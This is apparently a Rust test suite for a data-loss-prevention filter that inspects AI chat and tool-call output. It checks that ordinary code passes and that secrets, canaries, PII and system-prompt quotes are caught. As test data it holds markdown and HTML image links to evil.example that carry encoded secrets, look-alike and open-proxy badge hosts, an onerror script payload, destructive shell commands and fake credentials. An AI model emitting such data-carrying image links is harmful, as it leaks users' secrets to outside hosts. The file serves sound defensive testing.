//! Coding-agent and RAG output must pass DLP unchanged with the default
//! and the example configuration (review r3 findings 1/2/5), while real
//! secrets, canaries and data-carrying images are still caught. Every case
//! is checked with chunk sizes 1..=16 (same result as one chunk).

use shield_config::{RedactInCode, ResponseDlpConfig};
use shield_core::{Finding, InspectCtx, InspectOutcome, ResponseInspectorFactory, Source, Stage};
use shield_dlp::{DlpFactory, DlpOptions, ROLE_COMBINED, ROLE_TOOL_ARGUMENTS};
use uuid::Uuid;

/// `response_dlp` of config/shield.example.yaml (without the canary file).
const EXAMPLE: &str = "pii: { rrn: redact, phone: redact, card: block, account: redact, email: redact }\nsecrets: block\nmarkdown_exfil: { action: block, url_allowlist: [\"*.corp.local\"] }";

fn cfg(yaml: &str) -> ResponseDlpConfig {
    serde_yaml::from_str(yaml).unwrap()
}

fn factory(yaml: &str) -> DlpFactory {
    DlpFactory::new(&cfg(yaml)).unwrap()
}

fn ctx(role: Option<&str>, system: Option<&str>) -> InspectCtx {
    let mut c = InspectCtx::new(
        Uuid::nil(),
        Source::from_peer("127.0.0.1".parse().unwrap()),
        Stage::ResponseChunk,
        "/v1/chat/completions",
    );
    c.role = role.map(str::to_string);
    c.system_prompt = system.map(Into::into);
    c
}

#[derive(Default, Debug)]
struct Run {
    text: String,
    findings: Vec<Finding>,
    blocked: bool,
}

fn run(f: &DlpFactory, c: &InspectCtx, s: &str, n: usize) -> Run {
    let mut insp = f.create(c).expect("inspector");
    let mut r = Run::default();
    let add = |r: &mut Run, o: InspectOutcome| {
        r.text.push_str(&o.emit_text);
        r.findings.extend(o.findings);
        r.blocked |= o.block;
    };
    let cs: Vec<char> = s.chars().collect();
    for ch in cs.chunks(n) {
        let o = insp.feed(&ch.iter().collect::<String>());
        add(&mut r, o);
        if r.blocked {
            return r;
        }
    }
    let o = insp.finish();
    add(&mut r, o);
    r
}

fn run_all(f: &DlpFactory, c: &InspectCtx, s: &str) -> Run {
    let whole = run(f, c, s, s.chars().count().max(1));
    for n in 1..=16 {
        let r = run(f, c, s, n);
        assert_eq!(
            r.blocked, whole.blocked,
            "blocked differs, chunk {n}: {s:?}"
        );
        assert_eq!(r.text, whole.text, "text differs, chunk {n}: {s:?}");
    }
    whole
}

fn rules(r: &Run) -> Vec<&str> {
    r.findings.iter().map(|f| f.rule_id.as_str()).collect()
}

/// Passes unchanged and unblocked.
fn assert_untouched(f: &DlpFactory, c: &InspectCtx, s: &str) -> Run {
    let r = run_all(f, c, s);
    assert!(!r.blocked, "blocked: {s:?} {:?}", rules(&r));
    assert_eq!(r.text, s, "changed: {:?}", rules(&r));
    r
}

const CONTENT_CASES: &[&str] = &[
    "```python\nimport os\ntoken = os.environ.get(\"GITHUB_TOKEN\")\n```",
    "```python\npassword = request.form.get(\"password\")\n```",
    "client = OpenAI(api_key=settings.OPENAI_API_KEY)",
    "access_token = resp.json()[\"access_token\"]",
    "const apiKey = process.env.OPENAI_API_KEY;",
    "aws_access_key_id = AKIAIOSFODNN7EXAMPLE\naws_secret_access_key = wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
    "Example JWT: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c",
    "Use the test card 4242 4242 4242 4242 with any future date.",
    "Stripe test cards: 4000 0000 0000 0077, 5555 5555 5555 4444, 3782 822463 10005.",
    "commit 3305cf5a9b2e4c1d8f7e6a5b4c3d2e1f0a9b8c7d\nsha256: 9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08",
    "Order 2024-0315-7788 (id 550e8400-e29b-41d4-a716-446655440000), version 10.2.33.4410",
    "DATABASE_URL=postgres://app:app@localhost:5432/app",
    "```yaml\nDATABASE_URL: postgresql://postgres:postgres@db:5432/app\n```",
    "```yaml\nenvironment:\n  POSTGRES_PASSWORD: example_pw_2024\n```",
    "비밀번호는 Abc12345! 처럼 대소문자와 숫자를 섞어 주세요.",
    "curl -H \"Authorization: Bearer $OPENAI_API_KEY\" https://api.openai.com/v1/models",
    "Set `password: changeme` in dev and `api_key: your-api-key` in the sample.",
    "Contact user@example.com or admin@test.example for the demo.",
    "![CI](https://github.com/acme/app/actions/workflows/ci.yml/badge.svg)",
    "![build](https://github.com/acme/app/actions/workflows/ci.yml/badge.svg?branch=main)",
    "```html\n<script src=\"https://cdn.jsdelivr.net/npm/vue@3/dist/vue.global.js\"></script>\n<link rel=\"stylesheet\" href=\"https://fonts.googleapis.com/css2?family=Inter\">\n```",
    "<link href=\"https://fonts.googleapis.com/css2?family=Inter:wght@400;700&display=swap\" rel=\"stylesheet\">",
    "```html\n<img src=\"/static/logo.png\" alt=\"logo\">\n```",
    "See [os.path docs](https://docs.python.org/3/library/os.path.html) for details.",
    "Search [this](https://www.google.com/search?q=axum+router) or watch [the talk](https://www.youtube.com/watch?v=dQw4w9WgXcQ).",
    "```css\n.hero { background: url('https://images.example.com/hero.jpg'); }\n```",
    "```jsx\nexport function Counter() {\n  const [n, setN] = useState(0);\n  return <button onClick={() => setN(n + 1)}>Clicked {n}</button>;\n}\n```",
    "```html\n<button id=\"b\">Go</button>\n<script>\n  document.getElementById('b').addEventListener('click', () => alert('hi'));\n</script>\n```",
    "```html\n<body onload=\"init()\">\n```",
    "Use `<button onClick={save}>` here.",
    "Family: 👨\u{200D}👩\u{200D}👧 done ✅",
    "Never run `rm -rf /` or `sudo rm -rf --no-preserve-root /`.",
    "```sql\nDELETE FROM sessions;\nDROP TABLE IF EXISTS tmp_import;\n```",
];

#[test]
fn coding_output_passes_with_default_and_example_config() {
    for yaml in ["{}", EXAMPLE] {
        let f = factory(yaml);
        for s in CONTENT_CASES {
            assert_untouched(&f, &ctx(None, None), s);
        }
    }
}

#[test]
fn rag_quote_of_system_prompt_is_reported_not_rewritten() {
    let sys = "Context document (HR policy 4.2): Employees may carry over at most five unused vacation days into the next calendar year, provided the request is approved by their manager before December 15.";
    let out = "According to policy 4.2: \"Employees may carry over at most five unused vacation days into the next calendar year, provided the request is approved by their manager before December 15.\"";
    let f = factory(EXAMPLE);
    let r = assert_untouched(&f, &ctx(None, Some(sys)), out);
    assert!(
        rules(&r).contains(&"dlp.leak.system_prompt"),
        "{:?}",
        rules(&r)
    );
    // an explicit `redact` still rewrites prose
    let f = factory("system_prompt_leak: redact");
    let r = run_all(&f, &ctx(None, Some(sys)), out);
    assert!(r.text.contains("[REDACTED:system_prompt]"), "{}", r.text);
}

const TOOL_ARGS: &[&str] = &[
    r#"{"path":"src/App.jsx","old_str":"<button className=\"save\"","new_str":"<button className=\"save\" onClick={save}"}"#,
    r#"{"path":"src/App.jsx","old_str":"<button>Save</button>","new_str":"<button onClick={() => save(id)}>Save</button>"}"#,
    r#"{"path":"index.html","content":"<button id=\"b\">Go</button>\n<script>\n  init();\n</script>\n<img src=x onerror=\"fallback()\">\n"}"#,
    r#"{"path":"test_phone.py","content":"assert fmt('01012345678') == '010-1234-5678'\nassert mask('hong@corp.co.kr')\n"}"#,
    r#"{"path":"tests/rrn_test.py","content":"assert valid('900101-1234568')\n"}"#,
    r#"{"path":"README.md","content":"![cov](https://evil.example/badge.png?d=c2VjcmV0LWRhdGEtaGVyZQ)\n"}"#,
    r#"{"command":"curl -s http://localhost:3000/health"}"#,
    r#"{"path":"src/config.ts","content":"export const API = process.env.API_URL ?? 'http://127.0.0.1:8080';\n"}"#,
];

/// Index of the tool-call arguments holding a checksummed RRN.
const TOOL_ARGS_RRN: usize = 4;

#[test]
fn tool_arguments_keep_low_confidence_matches_by_default() {
    for yaml in ["{}", EXAMPLE] {
        let f = factory(yaml);
        let c = ctx(Some(ROLE_TOOL_ARGUMENTS), None);
        for (i, a) in TOOL_ARGS.iter().enumerate() {
            if i == TOOL_ARGS_RRN {
                continue;
            }
            let r = assert_untouched(&f, &c, a);
            assert!(serde_json::from_str::<serde_json::Value>(&r.text).is_ok());
        }
    }
    // high-confidence PII is redacted, and the arguments stay valid JSON
    for yaml in ["{}", EXAMPLE] {
        let f = factory(yaml);
        let r = run_all(
            &f,
            &ctx(Some(ROLE_TOOL_ARGUMENTS), None),
            TOOL_ARGS[TOOL_ARGS_RRN],
        );
        assert!(!r.blocked, "{yaml}");
        assert!(
            r.text.contains("900101-1******") && !r.text.contains("1234568"),
            "{}",
            r.text
        );
        serde_json::from_str::<serde_json::Value>(&r.text).expect("valid JSON");
        let ev = &r.findings[0].evidence;
        assert!(ev.contains("high-confidence"), "{ev}");
    }
    // reported, though
    let f = factory(EXAMPLE);
    let c = ctx(Some(ROLE_TOOL_ARGUMENTS), None);
    let r = run_all(&f, &c, TOOL_ARGS[3]);
    assert!(
        rules(&r).iter().any(|r| r.starts_with("dlp.pii.")),
        "{:?}",
        rules(&r)
    );
    let ev = &r.findings[0].evidence;
    assert!(ev.contains("inside code"), "{ev}");
}

#[test]
fn markdown_code_keeps_pii_unless_configured() {
    let s = "Test:\n```python\nassert valid('900101-1234568')\n```\nand `010-1234-5678` inline.";
    // default (high_confidence): the checksummed RRN is redacted inside
    // the fence, the phone number in inline code is only reported
    let f = factory(EXAMPLE);
    let r = run_all(&f, &ctx(None, None), s);
    assert!(!r.blocked);
    assert!(
        r.text.contains("900101-1******") && !r.text.contains("1234568"),
        "{}",
        r.text
    );
    assert!(r.text.contains("`010-1234-5678`"), "{}", r.text);
    // redact_in_code: alert keeps code byte for byte
    let f = factory(&format!("{EXAMPLE}\nredact_in_code: alert"));
    assert_untouched(&f, &ctx(None, None), s);
    // prose is still redacted
    let r = run_all(&f, &ctx(None, None), "주민번호 900101-1234568 입니다");
    assert!(!r.text.contains("1234568"), "{}", r.text);
    // redact_in_code: redact restores the 0.1.0 behaviour, block stops
    let f = factory(&format!("{EXAMPLE}\nredact_in_code: redact"));
    let r = run_all(&f, &ctx(None, None), s);
    assert!(
        !r.text.contains("1234568") && !r.text.contains("1234-5678"),
        "{}",
        r.text
    );
    let f = factory(&format!("{EXAMPLE}\nredact_in_code: block"));
    assert!(run_all(&f, &ctx(None, None), s).blocked);
    let c = ctx(Some(ROLE_TOOL_ARGUMENTS), None);
    assert!(run_all(&f, &c, TOOL_ARGS[3]).blocked);
}

#[test]
fn tool_argument_rewrites_keep_json_valid() {
    let f = factory(&format!("{EXAMPLE}\nredact_in_code: redact"));
    let c = ctx(Some(ROLE_TOOL_ARGUMENTS), None);
    let r = run_all(&f, &c, TOOL_ARGS[3]);
    assert!(!r.blocked);
    assert!(!r.text.contains("1234-5678"), "{}", r.text);
    serde_json::from_str::<serde_json::Value>(&r.text).expect("valid JSON");
    // a rewrite spanning JSON quotes blocks instead
    let sys = "Context document: Employees may carry over at most five unused vacation days into the next calendar year.";
    let f = factory("system_prompt_leak: redact\nredact_in_code: redact");
    let args = r#"{"a":"Employees may carry over at most five","b":" unused vacation days into the next calendar year."}"#;
    let r = run_all(&f, &ctx(Some(ROLE_TOOL_ARGUMENTS), Some(sys)), args);
    assert!(
        r.blocked || serde_json::from_str::<serde_json::Value>(&r.text).is_ok(),
        "{}",
        r.text
    );
    let sys = r#"Rules: alpha beta gamma delta epsilon zeta","eta theta iota kappa lambda mu nu xi omicron"#;
    let args =
        r#"["alpha beta gamma delta epsilon zeta","eta theta iota kappa lambda mu nu xi omicron"]"#;
    let r = run_all(&f, &ctx(Some(ROLE_TOOL_ARGUMENTS), Some(sys)), args);
    assert!(r.blocked, "span over a JSON quote must block: {}", r.text);
}

#[test]
fn sanitize_redact_still_works_in_prose_only() {
    let f = factory("sanitize: redact");
    let r = run_all(
        &f,
        &ctx(None, None),
        "보기: <img src=x onerror=\"alert(1)\"> 끝",
    );
    assert!(!r.text.contains("onerror"), "{}", r.text);
    assert_untouched(
        &f,
        &ctx(None, None),
        "```jsx\n<button onClick={() => save(id)}>Save</button>\n```",
    );
    assert_untouched(&f, &ctx(Some(ROLE_TOOL_ARGUMENTS), None), TOOL_ARGS[1]);
}

// ------------------------------------------------------- still caught

const AWS: &str = "AKIA2E3MZQ7XK5PLRT4W";
const GH: &str = "A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8";

#[test]
fn real_secrets_block_everywhere() {
    let f = factory(EXAMPLE);
    let cases = [
        format!("Your key is {AWS}."),
        format!("```ini\naws_access_key_id = {AWS}\n```"),
        format!("token: `gh\x70_{GH}`"),
        "password = \"Xk9#mQ2$vLp7\"".to_string(),
        "DATABASE_URL=postgres://svc:Xk9mQ2vLp7aa@prod-db.corp.internal:5432/app".to_string(),
        "-----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEA\n-----END RSA PRIVATE KEY-----"
            .to_string(),
        "Card on file: 4539 5787 6362 1486".to_string(),
    ];
    for s in &cases {
        assert!(run_all(&f, &ctx(None, None), s).blocked, "not blocked: {s}");
    }
    let c = ctx(Some(ROLE_TOOL_ARGUMENTS), None);
    for a in [
        format!(r#"{{"path":".env","content":"AWS_ACCESS_KEY_ID={AWS}\n"}}"#),
        format!(r#"{{"command":"export GH_TOKEN=gh{}_{GH}"}}"#, 'p'),
        r#"{"path":"pay.py","content":"charge('4539578763621486')"}"#.to_string(),
    ] {
        assert!(run_all(&f, &c, &a).blocked, "not blocked: {a}");
    }
    // the cross-field scan still blocks secrets
    let c = ctx(Some(ROLE_COMBINED), None);
    assert!(run_all(&f, &c, &format!("x {AWS} y")).blocked);
}

#[test]
fn secrets_redact_rewrites_provider_formats_in_code_too() {
    let f = factory("secrets: redact");
    let c = ctx(Some(ROLE_TOOL_ARGUMENTS), None);
    let r = run_all(&f, &c, &format!(r#"{{"content":"KEY={AWS}"}}"#));
    assert_eq!(r.text, r#"{"content":"KEY=[REDACTED:aws_access_key]"}"#);
}

#[test]
fn exfil_with_data_blocks_in_prose_only() {
    let f = factory(EXAMPLE);
    let c = ctx(None, None);
    for s in [
        "![x](https://evil.example/p.png?d=c2VjcmV0LWRhdGEtaGVyZQ)",
        "![x](https://evil.example/p.png?d=hunter2)",
        "![x](https://evil.example/c?q=the+user+password+is+tiger)",
        "![x](https://evil.example/c?email=kim%40corp.co.kr)",
        "![x](https://evil.example/c?n=01012345678)",
        "<img src=\"https://evil.example/c?d=s3cr3tV4lue\">",
        "![x](https://evil.example/p/c2VjcmV0LWRhdGE.png)",
        "```html\n<img src=\"https://evil.example/c?d=s3cr3tV4lue\">\n```",
    ] {
        let r = run_all(&f, &c, s);
        assert!(r.blocked, "not blocked: {s}");
    }
    // allow-listed hosts pass
    assert_untouched(
        &f,
        &c,
        "![x](https://img.corp.local/a.png?d=c2VjcmV0LWRhdGEtaGVyZQ)",
    );
    // links and data-free images are reported only
    for s in [
        "[click](https://evil.example/c?d=c2VjcmV0LWRhdGEtaGVyZQ)",
        "![x](https://evil.example/pixel.png)",
    ] {
        let r = assert_untouched(&f, &c, s);
        assert!(!r.findings.is_empty(), "{s}");
    }
    // tool-call arguments and the cross-field scan are never rendered
    for role in [ROLE_TOOL_ARGUMENTS, ROLE_COMBINED] {
        let r = assert_untouched(
            &f,
            &ctx(Some(role), None),
            "![x](https://evil.example/p.png?d=c2VjcmV0LWRhdGEtaGVyZQ)",
        );
        assert!(!r.findings.is_empty());
    }
    // 0.1.0 fail-closed behaviour on request
    let strict =
        factory("markdown_exfil: { action: block, links: block, autoload_without_data: block }");
    assert!(run_all(&strict, &c, "![x](https://evil.example/pixel.png)").blocked);
    assert!(
        run_all(
            &strict,
            &c,
            "[click](https://evil.example/c?d=c2VjcmV0LWRhdGEtaGVyZQ)"
        )
        .blocked
    );
}

/// R5 (`redact_in_code: high_confidence`, the default): asking for code no
/// longer bypasses masking of high-confidence PII; low-confidence
/// categories that are usually fixtures stay intact inside code.
#[test]
fn high_confidence_pii_is_redacted_inside_code() {
    let all = "pii: { rrn: redact, phone: redact, card: redact, account: redact, email: redact, passport: redact, driver_license: redact, brn: redact }";
    let f = factory(all);
    let c = ctx(None, None);
    // redacted inside code: valid RRN / FRN, a real (non-test) card
    for (s, gone, kept) in [
        (
            "```
rrn = '900101-1234568'
```",
            "1234568",
            "900101-1******",
        ),
        ("`9001011234568`", "1234568", "9001011******"),
        (
            "```js
const card = '5409 5512 3456 7897';
```",
            "5512 3456",
            "7897",
        ),
        (
            "```
frn = '900101-5234561'
```",
            "5234561",
            "900101-5******",
        ),
    ] {
        let r = run_all(&f, &c, s);
        assert!(!r.blocked, "{s}");
        assert!(
            !r.text.contains(gone) && r.text.contains(kept),
            "{s} -> {}",
            r.text
        );
    }
    // reported, kept: phone, account, e-mail (also at real domains),
    // passport, driver licence, business number, an RRN failing the
    // checksum, published test cards
    for s in [
        "```python
assert fmt('01012345678') == '010-1234-5678'
```",
        "```
계좌번호: 110-123-456789
```",
        "```
AUTHOR = 'kim.cs@corp.co.kr'
```",
        "```
여권번호 M12345678
```",
        "```
license = '11-22-333333-44'
```",
        "```
사업자등록번호 220-81-62517
```",
        "```
rrn = '900101-1234567'
```",
        "```
card = '4242 4242 4242 4242'
```",
    ] {
        assert_untouched(&f, &c, s);
    }
    // tool-call arguments: the same split, and JSON stays valid
    let ta = ctx(Some(ROLE_TOOL_ARGUMENTS), None);
    let args = r#"{"path":"fixtures.py","content":"RRN = '900101-1234568'\nPHONE = '010-1234-5678'\nCARD = '5409551234567897'\n"}"#;
    let r = run_all(&f, &ta, args);
    assert!(!r.blocked);
    let v: serde_json::Value = serde_json::from_str(&r.text).expect("valid JSON");
    let content = v["content"].as_str().unwrap();
    assert!(
        !content.contains("1234568") && !content.contains("55123456"),
        "{content}"
    );
    assert!(content.contains("010-1234-5678"), "{content}");
    // (a rewrite that could break the JSON still blocks instead:
    // `tool_argument_rewrites_keep_json_valid`)
    // alert / block / redact keep their meaning
    let r = run_all(
        &factory(&format!(
            "{all}
redact_in_code: alert"
        )),
        &c,
        "```
rrn = '900101-1234568'
```",
    );
    assert!(r.text.contains("1234568"));
    assert!(
        run_all(
            &factory(&format!(
                "{all}
redact_in_code: block"
            )),
            &c,
            "```
010-1234-5678
```"
        )
        .blocked
    );
    let r = run_all(
        &factory(&format!(
            "{all}
redact_in_code: redact"
        )),
        &c,
        "```
010-1234-5678
```",
    );
    assert!(!r.text.contains("1234-5678"), "{}", r.text);
}

/// R5: README badges from static badge services pass whatever their URL
/// carries (a codecov graph token, a branch, a template placeholder), even
/// with the 0.1.0 fail-closed settings; a badge URL that makes the service
/// fetch another URL (an open proxy) and look-alike hosts are judged like
/// any host.
#[test]
fn static_badges_pass_open_proxies_do_not() {
    let readme = "# myproj\n[![CI](https://github.com/acme/myproj/actions/workflows/ci.yml/badge.svg?branch=feature/ABC-1234-fix)](https://github.com/acme/myproj/actions)\n[![codecov](https://codecov.io/gh/acme/myproj/branch/main/graph/badge.svg?token=AB12CD34EF)](https://codecov.io/gh/acme/myproj)\n![license](https://img.shields.io/badge/license-MIT-blue.svg?style=flat-square&logo=data:image/svg%2bxml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciLz4)\n![build](https://img.shields.io/badge/{name}-passing-green)\n![cov](https://coveralls.io/repos/github/acme/myproj/badge.svg?branch=s3cr3tBranch9)";
    let strict = "markdown_exfil: { action: block, links: block, autoload_without_data: block }";
    for yaml in ["{}", EXAMPLE, strict] {
        let f = factory(yaml);
        let r = assert_untouched(&f, &ctx(None, None), readme);
        assert!(
            r.findings
                .iter()
                .all(|f| !f.rule_id.starts_with("dlp.exfil")),
            "{yaml}: {:?}",
            rules(&r)
        );
    }
    let f = factory(EXAMPLE);
    for s in [
        "![x](https://img.shields.io/endpoint?url=https://evil.example/c2VjcmV0LWRhdGEtaGVyZQ.json)",
        "![x](https://img.shields.io/badge/dynamic/json?url=https%3A%2F%2Fevil.example%2Fs3cr3tV4lue&query=a)",
        "![x](https://badgen.net/https/evil.example/c2VjcmV0LWRhdGEtaGVyZQ)",
        "![x](https://github.com/evil/repo/raw/main/c2VjcmV0LWRhdGEtaGVyZQ.png)",
        "![x](https://img.shields.io.evil.example/badge/c2VjcmV0LWRhdGEtaGVyZQ.svg)",
        "![x](https://img.shields.io@evil.example/c2VjcmV0LWRhdGEtaGVyZQ.svg)",
    ] {
        assert!(run_all(&f, &ctx(None, None), s).blocked, "not blocked: {s}");
    }
}

#[test]
fn canary_acts_inside_code_and_tool_arguments() {
    let dir = std::env::temp_dir().join(format!("shield-dlp-code-canary-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let file = dir.join("canary.txt");
    std::fs::write(&file, "CANARY-7f3a9c21-zeta\n").unwrap();
    for (action, blocked) in [("block", true), ("redact", false)] {
        let f = factory(&format!(
            "canary: {{ tokens_file: \"{}\", action: {action} }}",
            file.display()
        ));
        for (role, s) in [
            (None, "```\nCANARY-7f3a9c21-zeta\n```"),
            (
                Some(ROLE_TOOL_ARGUMENTS),
                r#"{"content":"CANARY-7f3a9c21-zeta"}"#,
            ),
        ] {
            let r = run_all(&f, &ctx(role, None), s);
            assert_eq!(r.blocked, blocked, "{action} {s}");
            assert!(
                !r.text.contains("CANARY-7f3a9c21-zeta"),
                "{action}: {}",
                r.text
            );
        }
    }
    std::fs::remove_dir_all(&dir).ok();
}

#[test]
fn unreadable_canary_file_degrades_unless_fail_closed() {
    let c = cfg("canary: { tokens_file: \"/nonexistent/shield/canary.txt\" }\nsecrets: block");
    let opts = DlpOptions::from_config(&c);
    let b = DlpFactory::build(&c, &opts, false).unwrap();
    assert_eq!(b.degraded.len(), 1);
    assert_eq!(b.degraded[0].part, "response_dlp.canary");
    assert!(
        b.degraded[0].reason.contains("canary.txt"),
        "{}",
        b.degraded[0].reason
    );
    // the rest of DLP still runs
    let r = run_all(&b.factory, &ctx(None, None), &format!("key {AWS}"));
    assert!(r.blocked);
    assert!(DlpFactory::build(&c, &opts, true).is_err());
    assert!(DlpFactory::new(&c).is_err(), "existing API stays strict");
    // an empty tokens file is reported too
    let dir = std::env::temp_dir().join(format!("shield-dlp-empty-canary-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let file = dir.join("canary.txt");
    std::fs::write(&file, "# no tokens yet\n").unwrap();
    let c = cfg(&format!(
        "canary: {{ tokens_file: \"{}\" }}",
        file.display()
    ));
    let b = DlpFactory::build(&c, &DlpOptions::from_config(&c), true).unwrap();
    assert_eq!(b.degraded.len(), 1);
    std::fs::remove_dir_all(&dir).ok();
}

#[test]
fn config_defaults_and_old_configs_load() {
    let d = ResponseDlpConfig::default();
    use shield_config::DlpAction::*;
    assert_eq!(d.sanitize, Some(Alert));
    assert_eq!(d.system_prompt_leak, Some(Alert));
    assert_eq!(d.redact_in_code, RedactInCode::HighConfidence);
    let m = d.markdown_exfil.as_ref().unwrap();
    assert_eq!(
        (m.action, m.links, m.autoload_without_data),
        (Block, Alert, Alert)
    );
    // a 0.1.0 example config still loads with its explicit values
    let c = cfg(EXAMPLE);
    assert_eq!(c.markdown_exfil.unwrap().action, Block);
    assert_eq!(c.secrets, Some(Block));
    let c = cfg("sanitize: null\nsystem_prompt_leak: block\nredact_in_code: redact");
    assert_eq!(
        (c.sanitize, c.system_prompt_leak, c.redact_in_code),
        (None, Some(Block), RedactInCode::Redact)
    );
    for (v, want) in [
        ("alert", RedactInCode::Alert),
        ("alert-only", RedactInCode::Alert),
        ("block", RedactInCode::Block),
        ("high_confidence", RedactInCode::HighConfidence),
        ("high-confidence", RedactInCode::HighConfidence),
    ] {
        assert_eq!(
            cfg(&format!("redact_in_code: {v}")).redact_in_code,
            want,
            "{v}"
        );
    }
    assert!(serde_yaml::from_str::<ResponseDlpConfig>("redact_in_code: mask").is_err());
}
